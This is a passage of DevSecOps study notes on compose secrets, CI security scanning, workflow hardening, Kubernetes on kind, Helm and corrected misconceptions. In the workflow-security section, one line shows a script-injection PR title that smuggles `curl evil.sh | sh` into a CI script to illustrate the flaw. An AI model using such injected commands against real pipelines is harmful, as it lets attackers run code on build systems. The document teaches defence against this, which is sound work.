- **Secrets as files:** compose's `secrets:` mounts each file at `/run/secrets/<name>`; the service reads it via a `*_FILE` variable. The value doesn't show up in `docker inspect` or `/proc/<pid>/environ`. Files 0644 (containers run as other users), folder 0700 (only you can open it), folder git-ignored.
- **`$$` in a compose file** = a literal `$` for the container's shell. A single `$` is filled in by compose from your laptop's environment (that's how `${PAYMENTS_LATENCY_MS:-0}` works).
- **`"127.0.0.1:8080:8080"`, not `"8080:8080"`:** the short form listens on every network interface, so anyone on the same Wi-Fi could open the shop and the otel-lgtm Grafana, which gives anonymous visitors admin rights.
- **The edge (Caddy) plays CloudFront + API Gateway:** one origin for the app, `/api` and `/auth` (so no CORS), a fresh `X-Request-Id` per API call, the CSP on app pages, and a 404 in the API's error shape for unknown `/api` routes.
- **Issuer vs JWKS URL:** the token says `iss = http://localhost:8080/auth` (the address the browser used), so the services must expect exactly that string, but *they* fetch the signing keys from `http://idp:8080/auth/jwks` (inside the Docker network, `localhost` would mean the container itself).
- **Logs path = the Kubernetes path:** services print JSON to stdout → Docker writes it to a file → the collector reads the files → Loki. In Loki the request ID is *structured metadata*, so search `{service_name=~".+"} | request_id = "<id>"` (not `|= "<id>"`, which searches the log text).
- **Seen live, slow payments:** 504 after 3.1 s; Loki found 6 lines from orders, products and payments (payments logged 499: "caller gave up"), all with one trace_id; Tempo showed 12 spans with the payments call taking 3001 ms. From the request ID on screen to the slow service in two clicks.
- **Someone else's order is a 404, even for an admin:** the query is `WHERE id = … AND user_sub = …`. Changing an ID in a URL to read other people's data is called **BOLA/IDOR** (#1 in the OWASP API Security Top 10). 404, not 403, so the answer doesn't confirm the order exists. The `admin` group only allows adding products.
- **409 vs 422:** the same Idempotency-Key with a different body → **409 Conflict** (clashes with what's already stored). An unknown product → **422** (the request itself is invalid).


## 26. CI security gates (Phase 2, 2026-12-01)
- **Four kinds of scanning, by what they look at:**
  - **SAST** (semgrep, CodeQL): *our own code*, without running it. "This SQL is built with an f-string", "this URL comes from input".
  - **SCA** (trivy fs, Dependabot): *other people's code we depend on*. Lockfiles are compared with databases of known CVEs.
  - **IaC / config** (checkov, trivy misconfig, hadolint): *how things are set up*. Dockerfiles, Terraform, Kubernetes, the API contract.
  - **DAST** (ZAP, Phase 7): the *running* app, attacked from outside like a stranger would. The only one that needs a deployed app.
  - Plus **secrets** (gitleaks: the whole git history) and **image** scanning (trivy image: everything inside the built image, base OS included).
- **SARIF** = one JSON format for "findings" that every scanner can write. GitHub reads it into the Security tab and PR annotations, so 6 different tools show up in one place.
- **Why the gate is "fixable High/Critical":** a gate that fails on things nobody can fix (Debian's libssl CVE with no fix yet) gets switched off within a week. `--ignore-unfixed` fails only when an upgrade exists; the unfixable ones are still *reported*.
- **Accepting a risk = narrow + reason + expiry:** `.trivyignore.yaml` names the CVE, the library and the file, says why, and expires (2027-01-31). After that the finding comes back and the PR fails again, so nobody forgets it. Tested: with a past date the gate fails.
- **Triage, three answers:** *fix it* (the unbounded product list, SQL built with f-strings), *accept it in the code with the reason* (`# nosemgrep: <rule>`, `# checkov:skip=<id>:<reason>`, never a global skip), or *it's a false positive, say why* (the healthcheck URL is fixed). The scanners found 2 real improvements in code that already passed 300+ tests.
- **Secure by default:** the API contract used to say "public unless a route says otherwise". Flipped: a new route that forgets its security is protected, not public. Defaults matter because people forget.
- **Supply-chain cooldown:** npm `min-release-age=7`, uv `exclude-newer = "7 days"`, Dependabot `cooldown: 7`. Malicious releases (npm worms, hijacked packages) are usually found and pulled within days; waiting a week avoids most of them. It made us step uvicorn back from a 3-day-old release.
- **Workflow security (what zizmor checks):**
  - `permissions: {}` at the top, then the minimum per job: a compromised step can't push code or edit releases.
  - Actions pinned by **commit SHA**; tags can be moved (tj-actions 2025). Tool images pinned by **digest**.
  - `persist-credentials: false`: don't leave the token in `.git/config` for later steps to read.
  - `pull_request`, never `pull_request_target`: a stranger's PR (from a fork) gets a read-only token and no secrets.
  - **Script injection:** `run: echo "${{ github.event.pull_request.title }}"` pastes the title INTO the script; a title like `"; curl evil.sh | sh; echo "` runs. Pass it through `env:` and use `"$TITLE"` instead.
  - `--redact` on gitleaks: CI logs of a public repo are public; never print a found secret there.
- **Defense in layers, seen in the demo PR:** the laptop hook blocked the fake key; `--no-verify` skipped it; CI caught it anyway. GitHub's push protection didn't block it (it only knows real provider patterns), which is why gitleaks exists.
- **A green check proves only what it ran.** After each CI run we read the logs: test counts (164 / 148 / 57, 0 skipped), "sha256 verified" for every downloaded tool, and the 5 "open alerts" that turned out to be accepted findings GitHub still displayed.


## 27. Kubernetes basics on kind (Phase 3, step 1: payments by hand, 2026-12-01)
- **kind** runs each Kubernetes node as a Docker container. **Control plane** = API server + scheduler + etcd (the cluster's brain; on EKS, AWS runs it); **workers** run our pods. Whether NetworkPolicies work depends on the **CNI** (network plugin); kind's kindnetd enforces them (tested).
- **Pod** = one running copy (disposable, new IP each time). **Deployment** = "keep N pods from this blueprint" (via a ReplicaSet). **Service** = one stable name/IP in front of changing pods; it sends traffic only to *ready* pods.
- **Labels** are free-form `key: value` tags; selectors find objects by them. `app.kubernetes.io/name` / `part-of` are Kubernetes' *recommended* labels (a convention tools understand); you may add your own. Selectors must use labels that never change (`name`), since a Deployment's selector is immutable. Labels are just text: anyone who can create a pod can copy a label, so a NetworkPolicy "from orders" trusts whoever can create pods in the namespace.
- **Named ports:** `port: http` in a probe or `targetPort: http` in a Service means "the container port named http" (8080). The number is written once. The protocol is a separate field (`httpGet` + `scheme: HTTP`).
- **Service `port` vs `targetPort`:** `port` = what callers dial on the Service's virtual IP (nothing listens there; kube-proxy rules forward it); `targetPort` = where the app really listens in the pod. They can differ (80 → 8080); we keep 8080 so the compose URLs work unchanged.
- **Probes:** readiness fails → taken out of the Service (not restarted), which is how a graceful drain works; liveness fails N times → container restarted. `terminationGracePeriodSeconds` must cover the app's own shutdown (payments: 3 s drain + 35 s + 5 s → 45).
- **requests vs limits:** requests = what the scheduler reserves; limits = the ceiling (memory over the limit → OOMKilled; CPU over → throttled).
- **Pod Security Admission `restricted`** (a namespace label) rejects pods that could run as root, escalate, keep capabilities or skip seccomp. Seen: a root pod was refused with the exact reasons.
- **`automountServiceAccountToken: false`:** removes the pod's Kubernetes API credential, nothing else (see misconceptions).
- **Server-side dry run catches more:** `kubectl apply --dry-run=client` accepted a `matchlabels` typo; `--dry-run=server` rejected it ("unknown field"). YAML keys are case-sensitive.
- **Argo CD objects:** an **Application** = "deploy this Git folder into this namespace and keep it so"; an **AppProject** = the rules Applications must follow (allowed repos, namespaces, resource kinds); **app of apps** = one root Application whose folder contains other Application files, so one `kubectl apply` bootstraps everything and adding an app is a commit. Sync waves order them; Argo CD needs a health check for Application objects for the waves to wait.
- **CRD vs custom resource:** installing Argo CD adds the *kinds* Application/AppProject (CRDs); we write *objects* of those kinds, like we write Deployments, not the Deployment kind.


## 28. Helm (taught, then dropped) and one set of manifests everywhere (P3.3, 2026-12-02)
- **Why Helm exists:** 3 services × 2 environments = 6 near-copies of the same ~90-line manifest; a change (e.g. adding a ServiceAccount) must be made 6 times and one gets forgotten. Helm = template with blanks + values files → plain YAML; the cluster only ever sees ordinary objects. It is three things: template engine, package format (**chart**), release manager (**release** = one installed copy with a name, **revision** = each install/upgrade/rollback). With Argo CD, only the template engine is used; history and rollback come from Git.
- **`Chart.yaml`** (the only Helm file taught): `apiVersion: v2` is Helm's file format, not a Kubernetes API; `version` is the chart's own SemVer and must be text (`version: 1` fails: YAML reads it as a number); `appVersion` is pointless for a chart shared by three apps.
- **Decision 22 (Oggy):** no chart of our own. Plain manifests written with **staging values**, the same files on kind and on EKS.
- **What can't be identical on kind and EKS** (because it only exists on AWS): the database (RDS lives inside the VPC and accepts only AWS-signed IAM tokens), the login issuer (Cognito), TargetGroupBinding/ExternalSecret (their kinds come from AWS-only controllers: "no matches for kind" on kind), image signature checks (signatures live in ECR). These go in `envs/<place>/`: one `shop-settings` ConfigMap (read with `envFrom`) + place-only objects.
- **Same image name on kind as on AWS:** tag the laptop build with the exact ECR name, `kind load` it, use `imagePullPolicy: IfNotPresent`: the node finds it locally ("already present on machine") and never contacts ECR. Forget the load (or a different tag) → `ErrImagePull`. `Never` would also work on kind but would break on EKS, so `IfNotPresent` is the one value that works in both places.

---

## Misconceptions corrected (keep an eye on these)

| Oggy's original idea | Correct model |
|---|---|
| "API Gateway is protected by a security group that allows the CDN's security group" | API Gateway (public) and CloudFront have **no security groups**. Use the secret header + WAF. Security groups are for VPC resources (ALB, RDS, nodes) |
| "Argo CD sees my code push and deploys it" | Argo CD watches the **GitOps repo**. CI builds the image and commits the **tag**, and *that's* what Argo CD reacts to |
| "Different pods means the DB is protected from DROP TABLE" | Protection comes from **separate identities**: service account → IAM role → DB user → SQL grants. The app's DB user has no DDL rights |
| "Service accounts mean an attacker can't steal credentials" | An attacker in the pod gets the pod's credentials. They're short-lived, scoped and network-bound, and that's the protection |
| "A JWT is a session" / "users are in our DB" | A JWT is stateless and self-contained (verified, not looked up). Users are in Cognito, and we store only `sub` |
| Answering "authentication" without the layer or code | Always give **what** fails, **where** (which component, which logs) and **which status code** |
| "We pin actions by SHA because we tag our images with the commit SHA" (Phase 0 checkpoint) | Two different things. **Image tag `sha-xxxxxxx`** = *our* image, named after *our* commit, for traceability. **`uses: actions/checkout@<SHA>`** = pinning *someone else's* code to an exact, unchangeable commit, because tags like `@v4` can be moved by whoever controls that repo (tj-actions 2025, Trivy 2026) |
| ".gitignore (or a vault) stops leaked keys next time" (Phase 0 checkpoint) | Revoke and rotate first: that part was right. Deleting the file doesn't help, because history keeps it and bots scrape GitHub within minutes. Also check CloudTrail for use of the key. `.gitignore` only protects files it names; a key pasted into `config.py` gets committed anyway. The real fix is **no long-lived key at all** (SSO, OIDC, Pod Identity), with Secrets Manager for the secrets that must exist |
| "Why run Gitleaks in CI if it runs on the laptop?" (didn't know) | The laptop hook is **optional**: `--no-verify` skips it, a fresh clone has no hooks until `pre-commit install`, and edits made in GitHub's web editor never touch your laptop. It only scans staged changes; CI scans the **whole history** on a machine the team controls. Laptop = fast feedback, CI = the consistent check |
| "`/payments` in the Dockerfile is a directory; you have to point to a file to start an app" (P1.9) | You do point to a file: `/payments` **is** the file, a compiled executable at the image root (`file` says "ELF 64-bit executable, statically linked"). The folder `services/payments/` is the build context on the laptop; the source stays in the build stage. `CMD ["node", "server.js"]` = program `node` reads your file; `ENTRYPOINT ["/payments"]` = your code is already the program |
| "Distroless + Trivy limit what an attacker can do inside the container" (Phase 1 checkpoint, half right) | Distroless is right (no shell, no package manager, no curl). Trivy is a **before-shipping** check: it keeps known-vulnerable packages out but does nothing once someone is inside. After a break-in, the limits are distroless + **non-root `USER 65532`** (+ read-only filesystem and dropped capabilities on Kubernetes). Prevent ≠ contain. They can still do whatever the app can (read its DB password file, call other services), hence NetworkPolicies |
| "Services check the JWT to know who is ordering" (Phase 1 checkpoint, partly right) | They do need the `sub`, but the gateway could pass it in a header. The reason to verify the **signature again** is that a service can't trust anything unsigned that reaches it: a compromised pod calling `orders:8080` directly, or a new gateway route without an authorizer, could claim any user. Defense in depth. Seen live: the tampered token got 401 from the service itself |
| "Can SQL injection DROP the orders table?" (Phase 1 checkpoint, didn't know) | No. Tables are owned by `orders_owner` (only an owner can DROP; no grant can give it); the app connects as `orders_app` with only SELECT/INSERT/UPDATE. Shown live: `DROP TABLE orders` → "must be owner of table orders", `DELETE` → "permission denied". Injection could still READ everything (SELECT is allowed), so parameterized queries are the first defense and grants limit the damage |
| "`automountServiceAccountToken: false` means the pod can't talk to other pods" (P3) | It only removes the token for the **Kubernetes API** (`/var/run/secrets/kubernetes.io/serviceaccount/token`, used for "list pods", "read Secrets"; RBAC decides). Pod-to-pod traffic is networking (CNI + NetworkPolicies) and never uses it. Shown live: the pod without a token still fetched a page from another pod. We remove it so a compromised payments pod has no cluster credential to steal |
| "Writing these CRDs" (meaning the Argo CD Application files) (P3) | CRDs *define new kinds* and come with the tool (Argo CD installs Application/AppProject). We write *objects* of those kinds (custom resources), just as we write Deployments, not the Deployment kind |
| "Trivy and SonarQube are the main thing in DevSecOps" | They're popular tools for **two categories** (Trivy: dependencies/images/IaC; SonarQube: code quality + SAST). DevSecOps is the **practice** of security at every stage. Many of the biggest wins aren't scanners at all: no long-lived keys, least privilege, signed images, pinning |

## Clarifications made while writing the design (2026-11-29)
- REST API methods get **one authorizer each**. Admin routes use the Lambda authorizer alone, and it fully verifies the JWT.
- **No CORS is needed** (same origin through CloudFront). This replaces the earlier "allow only our CloudFront domain".
- **ALB:** Terraform creates it, and Kubernetes only registers pods through a TargetGroupBinding.
- **The default CloudFront certificate can't enforce a TLS 1.2 minimum for viewers.** This is a known limitation, fixed by a custom domain.

## Glossary (quick)
| Term | Meaning |
|---|---|
| ALB | Application Load Balancer |
| ARN | an AWS resource ID |
| AZ | Availability Zone, i.e. a data center group |
| CVE | Common Vulnerabilities and Exposures: a vulnerability's ID |
| DAST / SAST / SCA | dynamic testing (running app) / static code analysis / dependency (software composition) analysis |
| ENI | a network interface in the VPC |
| ESO | External Secrets Operator |
| IaC | Infrastructure as Code |
| JWKS | the published public keys used to verify JWTs |
| KMS | AWS key management service |
| NAT | lets private subnets reach the internet outbound only |
| OAC | Origin Access Control: CloudFront's signed access to S3 |
| OIDC | OpenID Connect |
| PKCE | an extra login step that makes a stolen authorization code useless |
| PSA | Pod Security Admission |
| SARIF | the standard format for scanner results |
| SBOM | Software Bill of Materials, an image's ingredient list |
| SG | Security Group: a firewall on VPC network interfaces |
| SNI | the hostname sent at the start of TLS |
| SLSA | a framework for supply-chain levels, including build provenance |
| TTL | how long a cached copy lives |
| VPC | Virtual Private Cloud, our private network |
